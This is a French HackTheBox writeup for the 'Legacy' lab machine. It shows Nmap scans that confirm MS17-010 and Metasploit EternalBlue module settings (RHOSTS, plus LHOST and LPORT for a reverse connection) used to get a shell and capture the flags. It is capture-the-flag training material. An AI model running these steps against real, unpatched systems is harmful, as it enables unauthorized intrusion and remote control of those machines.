---
description: >-
  Legacy HackTheBox Easy Windows machine writeup covering SMB enumeration and Eternalblue exploitation (MS17-010) [Triple Z Exploit], with practical commands, foothold analysis, and privilege escalation notes.
icon: windows
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Legacy HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/Legacy" %}

{% hint style="warning" %}
**Skills:**

* SMB Enumeration
* Eternalblue Exploitation (MS17-010) \[Triple Z Exploit]
{% endhint %}

## Reconnaissance

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (2814).png" alt=""><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/{C7AD8C76-D8C3-4F1F-AAEF-0474008C8C4C}.png" alt=""><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS -n -Pn --min-rate 5000 -vvv 10.10.10.4 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/{5F8482C0-7066-44AA-83BF-D49B0FEDE417}.png" alt=""><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractPorts:**

Utilisation de la fonction extractPorts pour afficher de manière synthétique les ports ouverts et les copier dans le clipboard (135,139,445)

<figure><img src="../../../.gitbook/assets/{BD1E2AE5-B04D-4C5E-BC20-8C6FDDD104D2}.png" alt="" width="563"><figcaption></figcaption></figure>

Scan de la version des ports avec Nmap:

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p135,139,445 10.10.10.4 -oN targeted
```

<figure><img src="../../../.gitbook/assets/{031F43E8-FAFD-4C91-B986-A335F8C8C367}.png" alt=""><figcaption></figcaption></figure>

## Eternalblue Exploitation - SMB \[MS17-010]

L'analyse Nmap nous indique que le serveur cible exécute une version de Windows XP, ce qui nous permet de tenter l'exploitation de la vulnérabilité MS17-010.

Nous lançons un scan Nmap pour vérifier la présence de cette vulnérabilité :

```bash
nmap --script "vuln and safe" -p445 10.10.10.4 -oN smbScan
```

Ce scan confirme que la machine est vulnérable à MS17-010.

<figure><img src="../../../.gitbook/assets/{95C9F748-3BDD-4108-A0C9-342FEA968B50}.png" alt=""><figcaption></figcaption></figure>

### **Exploitation avec Metasploit**

Nous recherchons l'exploit dans Metasploit :

```
msfconsole 
search eternalblue 
```

Nous sélectionnons le premier exploit listé :

```
use 1
```

<figure><img src="../../../.gitbook/assets/image (2815).png" alt=""><figcaption></figcaption></figure>

Nous configurons les options :

```bash
set RHOSTS 10.10.10.4
set LHOST 10.10.14.50
set LPORT 443
```

<figure><img src="../../../.gitbook/assets/{F4CDB417-177D-4855-914B-48AF67C13A20}.png" alt="" width="563"><figcaption></figcaption></figure>

Puis, nous lançons l'exploit :

<figure><img src="../../../.gitbook/assets/{682A1B28-A6D8-40E0-9CC3-C3ABB75BE752}.png" alt=""><figcaption></figcaption></figure>

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (2816).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/{35B688E4-5129-4A78-9119-421B07F014A8}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{06533222-3DFF-4AA6-AD44-F458E9BE2102}.png" alt="" width="514"><figcaption></figcaption></figure>
